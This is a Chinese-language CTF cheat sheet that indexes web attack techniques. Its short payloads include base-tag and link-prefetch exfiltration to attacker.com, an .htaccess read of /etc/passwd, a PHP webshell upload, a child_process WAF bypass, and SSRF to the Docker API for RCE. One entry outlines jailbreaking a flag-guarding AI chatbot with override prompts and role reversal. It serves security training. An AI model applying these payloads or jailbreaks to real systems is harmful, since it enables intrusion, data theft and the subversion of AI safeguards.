`.jpg` 以 `text/html` 提供；`<form id="config">` 覆盖 JS 全局变量。见 [client-side.md](client-side.md#dom-clobbering--mime-mismatch)。

## 通过缓存代理的 HTTP 请求走私

利用不完整的 POST body 造成缓存代理失步以窃取 cookie。见 [client-side.md](client-side.md#http-request-smuggling-via-cache-proxy)。

## 路径遍历：URL 编码斜杠绕过

`%2f` 可绕过 nginx 路由匹配，但文件系统会解析它。见 [server-side-advanced.md](server-side-advanced.md#path-traversal-url-encoded-slash-bypass)。

## WeasyPrint SSRF 与文件读取 (CVE-2024-28184)

`<a rel="attachment" href="file:///flag.txt">` 或 `<link rel="attachment" href="http://127.0.0.1/admin">` -- WeasyPrint 会将获取的内容作为 PDF 附件嵌入，从而绕过请求头检查。可通过是否存在 `/Type /EmbeddedFile` 构成布尔 oracle。见 [server-side-advanced-4.md](server-side-advanced-4.md#weasyprint-ssrf--file-read-cve-2024-28184-nullcon-2026) 和 [cves.md](cves.md#cve-2024-28184-weasyprint-attachment-ssrf--file-read)。

## MongoDB 正则 / $where 盲注

从 `/.../i` 中跳出，使用 `a^/)||(<condition>)&&(/a^`。通过 `charCodeAt()` 二分查找进行提取。见 [server-side-advanced-4.md](server-side-advanced-4.md#mongodb-regex-injection--where-blind-oracle-nullcon-2026)。

## Pongo2 / Go 模板注入

上传文件中包含 `{% include "/flag.txt" %}` + 模板参数中的路径遍历。见 [server-side-advanced-4.md](server-side-advanced-4.md#pongo2--go-template-injection-via-path-traversal-nullcon-2026)。

## 上传含 PHP Webshell 的 ZIP

上传包含 `.php` 文件的 ZIP → 解压到 Web 可访问目录 → `file_get_contents('/flag.txt')`。见 [server-side-advanced-4.md](server-side-advanced-4.md#zip-upload-with-php-webshell-nullcon-2026)。

## 针对隐藏文件的 basename() 绕过

`basename()` 只会剥离目录部分，不会过滤同一目录下的 `.lock` 或隐藏文件。见 [server-side-advanced-4.md](server-side-advanced-4.md#basename-bypass-for-hidden-files-nullcon-2026)。

## 自定义线性 MAC 伪造

基于线性 XOR 的分块签名 → 从已知对中恢复 → 为目标伪造签名。见 [auth-and-access.md](auth-and-access.md#custom-linear-macsignature-forgery-nullcon-2026)。

## CSS/JS 付费墙绕过

位于 CSS 遮罩层（`position: fixed; z-index: 99999`）之后的内容仍然存在于原始 HTML 中。`curl` 或查看源码可立即绕过。见 [client-side.md](client-side.md#cssjs-paywall-bypass)。

## SSRF 到 Docker API 的 RCE 利用链

SSRF 访问 2375 端口上未认证的 Docker daemon。使用 `/archive` 提取文件，`/exec` + `/exec/{id}/start` 执行命令。当 SSRF 仅支持 GET 时，可通过内部 POST 中继串联。见 [server-side-advanced-2.md](server-side-advanced-2.md#ssrf-to-docker-api-rce-chain-h7ctf-2025)。

## 通过 xsi:type 的 Castor XML 反序列化 (Atlas HTB)

没有映射文件的 Castor XML `Unmarshaller` 会信任 `xsi:type` 属性，从而可实例化任意 Java 类。通过 ysoserial `CommonsBeanutils1` 经由 JNDI（Java Naming and Directory Interface）/ RMI（Remote Method Invocation）串联实现 RCE。需要 Java 11（不适用于 17+）。在 `pom.xml` 中检查 `castor-xml`。见 [server-side-advanced-2.md](server-side-advanced-2.md#castor-xml-deserialization-via-xsitype-polymorphism-atlas-htb)。

## Apache ErrorDocument 表达式文件读取 (Zero HTB)

`.htaccess` 包含 `ErrorDocument 404 "%{file:/etc/passwd}"` 可在 Apache 层读取文件，绕过 `php_admin_flag engine off`。需要 `AllowOverride FileInfo`。通过 SFTP 上传，发起 404 请求触发。见 [server-side-advanced-2.md](server-side-advanced-2.md#apache-errordocument-expression-file-read-zero-htb)。

## HTTP TRACE 方法绕过

在 GET/POST 返回 403 的端点可能响应 TRACE、PUT、PATCH 或 DELETE。使用 `curl -X TRACE` 测试。见 [auth-and-access.md](auth-and-access.md#http-trace-method-bypass-bypass-ctf-2025)。

## LLM/AI 聊天机器人越狱

守护 flag 的 AI 聊天机器人可通过系统覆盖提示词、角色反转或指令泄露请求绕过。轮换会话 ID 并逐步升级提示词强度。见 [auth-and-access.md](auth-and-access.md#llmai-chatbot-jailbreak-bypass-ctf-2025)。

## 管理机器人 javascript: URL Scheme 绕过

`new URL()` 只校验语法，不校验协议 — `javascript:` URL 会通过并在 Puppeteer 的已认证上下文中执行。目标页面上的 CSP/SRI 无关紧要，因为 JS 运行在导航上下文中。见 [client-side.md](client-side.md#admin-bot-javascript-url-scheme-bypass-dicectf-2026)。

## 通过图片加载时序的 XS-Leak + GraphQL CSRF (HTB GrandMonty)

HTML 注入 → meta refresh 重定向（CSP 绕过）→ 管理机器人加载攻击者页面 → JavaScript 向 `localhost` 的 GraphQL 端点通过 `new Image().src` 发起跨源 GET 请求 → 通过图片错误时序测量基于时间的 SQLi（`SLEEP(1)`）→ 逐字符外带 flag。GraphQL GET 请求可绕过 CORS 预检。见 [client-side.md](client-side.md#xs-leak-via-image-load-timing--graphql-csrf-htb-grandmonty)。

## React Server Components Flight 协议 RCE (Ehax 2026)

通过 `Next-Action` + `Accept: text/x-component` 请求头识别。CVE-2025-55182：伪造的 Flight chunk 利用 constructor 链实现服务端 JS 执行。通过 `NEXT_REDIRECT` 错误 → `x-action-redirect` 响应头外带。WAF 绕过：`'chi'+'ld_pro'+'cess'` 或十六进制 `'\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73'`。见 [server-side-advanced-4.md](server-side-advanced-4.md#react-server-components-flight-protocol-rce-ehax-2026) 和 [cves.md](cves.md#cve-2025-55182--cve-2025-66478-react-server-components-flight-protocol-rce)。

## Unicode 大小写折叠 XSS 绕过 (UNbreakable 2026)

**模式：** 消毒器正则使用仅限 ASCII 的匹配（`<\s*script`），但下游处理会应用 Unicode 大小写折叠（`strings.EqualFold`）。`<ſcript>`（U+017F Latin Long S）可绕过正则，但折叠后会变成 `<script>`。其他配对：`ı`→`i`、`K`（U+212A）→`k`。见 [client-side-advanced.md](client-side-advanced.md#unicode-case-folding-xss-bypass-unbreakable-2026)。

## CSS 字体字形 + 容器查询数据外带 (UNbreakable 2026)

**模式：** 通过 CSS 注入外带内联文本（无需 JS）。自定义字体会为每个字符分配唯一的字形宽度。容器查询匹配宽度范围以触发 background-image 请求 -- 每个字符一次请求。在严格 CSP 下也能工作。见 [client-side-advanced.md](client-side-advanced.md#css-font-glyph-width--container-query-exfiltration-unbreakable-2026)。

## Hyperscript / Alpine.js CDN CSP 绕过 (UNbreakable 2026)

**模式：** CSP 允许 `cdnjs.cloudflare.com`。从 CDN 加载 Hyperscript（`_=` 属性）或 Alpine.js（`x-data`, `x-init`）-- 它们执行来自消毒器不会剥离的 HTML 属性中的代码。见 [client-side-advanced.md](client-side-advanced.md#hyperscript-cdn-csp-bypass-unbreakable-2026)。

## Solidity 瞬态存储清除碰撞 (0.8.28-0.8.33)

**模式：** Solidity IR 管线（`--via-ir`）会为同一类型的持久变量和瞬态变量上的 `delete` 生成同名的 Yul 辅助函数。一个使用 `sstore`，另一个应使用 `tstore`，但去重只保留其中一个。利用方式：覆盖 `owner`（slot 0）——通过瞬态的 `delete`，或使持久的 `delete`（撤销授权）失效。规避方法：使用 `_lock = address(0)` 而非 `delete _lock`。见 [web3.md](web3.md#solidity-transient-storage-clearing-helper-collision-solidity-0828-0833)。

## Chrome Unicode URL 规范化绕过 (RCTF 2017)

Chrome 的 IDNA/punycode 规范化会将全角 Unicode 字符（U+FF00-U+FF5E）转换为 ASCII 等价字符，从而绕过域名上的长度检查和字符过滤。见 [client-side-advanced.md](client-side-advanced.md#chrome-unicode-url-normalization-bypass-rctf-2017)。

## 通过 base 标签劫持的 CSP Nonce 绕过 (BSidesSF 2026)

**模式：** CSP 使用 `script-src 'nonce-xxx'` 但缺少 `base-uri` 指令。注入 `<base href="https://attacker.com/">` 到带 nonce 的 `<script src="relative.js">` 之前 -- 脚本从攻击者服务器加载，却通过有效 nonce 满足 CSP。防御：始终包含 `base-uri 'self'`。见 [client-side-advanced.md](client-side-advanced.md#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026)。

## JA4/JA4H TLS 指纹匹配 (BSidesSF 2026)

**模式：** 服务端除 User-Agent 外，还通过 JA4（TLS ClientHello 指纹）和 JA4H（HTTP 请求头顺序指纹）验证浏览器身份。仅伪造 UA 会失败；必须匹配目标浏览器的 TLS 密码套件顺序和 HTTP 请求头序列。对于旧版浏览器，请运行真实浏览器。见 [auth-and-access.md](auth-and-access.md#ja4ja4h-tls-and-http-fingerprint-matching-bsidessf-2026)。

## 通过泄露的 JS 密钥实现客户端 HMAC 绕过 (Codegate 2013)

反混淆客户端 JS 以提取硬编码的 HMAC 密钥，然后在浏览器控制台中为任意请求伪造签名。见 [client-side-advanced.md](client-side-advanced.md#client-side-hmac-bypass-via-leaked-js-secret-codegate-2013)。

## SQLi 关键字分片绕过 (SecuInside 2013)

单遍 `preg_replace()` 关键字过滤器可通过在 payload 中嵌套被剥离的关键字来绕过：`unload_fileon` → `union`，发生在移除 `load_file` 之后。见 [server-side-exec-2.md](server-side-exec-2.md#sqli-keyword-fragmentation-bypass-secuinside-2013)。

## 通过剥离 STOP 操作码实现 Pickle 链式执行 (VolgaCTF 2013)

从第一个 payload 中剥离 pickle STOP 操作码（`\x2e`），拼接第二个 — 两次 `__reduce__` 调用会在单次 `pickle.loads()` 中执行。串联 `os.dup2()` 以输出到 socket。见 [server-side-deser.md](server-side-deser.md#pickle-chaining-via-stop-opcode-stripping-volgactf-2013)。

## XPath 盲注 (BaltCTF 2013)

`substring(normalize-space(../../../node()),1,1)='a'` — 通过响应长度 oracle 对 XML 数据存储进行基于布尔的盲注提取。见 [server-side-exec.md](server-side-exec.md#xpath-blind-injection-baltctf-2013)。

## 利用 SQLite 文件路径遍历绕过字符串相等判断 (Codegate 2013)

输入 `/../gamesim_GM` 无法通过 `== "GM"` 字符串检查，但文件系统会将 `/var/game_db/gamesim_/../gamesim_GM.db` 规范化为被拦截的路径。见 [server-side-advanced-2.md](server-side-advanced-2.md#sqlite-file-path-traversal-to-bypass-string-equality-codegate-2013)。

## 通过过滤词扩展操纵 PHP 序列化长度 (0CTF 2016)

序列化后的字符串过滤器会将 "where"（5 字符）替换为 "hacker"（6 字符）。重复 "where" N 次，使扩展溢出的字节数恰好足以注入一个序列化字段（`";}s:5:"photo";s:10:"config.php";}`）。见 [server-side-deser.md](server-side-deser.md#php-serialization-length-manipulation-via-filter-word-expansion-0ctf-2016)。

## 通过 link prefetch 绕过 CSP (Boston Key Party 2016)

`<link rel="prefetch" href="http://attacker.com/steal">` 不会被 CSP `script-src` 拦截。还有：`<meta http-equiv="refresh">`。无脚本数据外带。见 [client-side-advanced.md](client-side-advanced.md#csp-bypass-via-link-prefetch-boston-key-party-2016)。

## 通过 X-Forwarded-For 请求头的 XML 注入 (Pwn2Win 2016)

服务端未转义即根据请求头构造 XML。通过 X-Forwarded-For 注入 `</ip><admin>true</admin><ip>`；XML 解析先到先得。见 [server-side.md](server-side-2.md#xml-injection-via-x-forwarded-for-header-pwn2win-2016)。

## 利用 Base64 解码宽容性与参数覆盖绕过签名 (BCTF 2016)

`b64decode()` 会静默忽略非 base64 字符。在签名后附加 `&price=0` -- b64decode 会将其剥离，但参数解析器会处理它（后值优先）。见 [auth-infra.md](auth-infra.md#base64-decode-leniency-and-parameter-override-for-signature-bypass-bctf-2016)。

## 常见 Flag 位置

文件：`/flag.txt`, `/flag`, `/app/flag.txt`, `/home/*/flag*`。环境变量：`/proc/self/environ`。数据库：`flag`, `flags`, `secret` 表。响应头：`x-flag`, `x-archive-tag`, `x-proof`。DOM：`display:none` 元素、`data-*` 属性。
各类别的批量 payload 字典见 pat-reference.md。
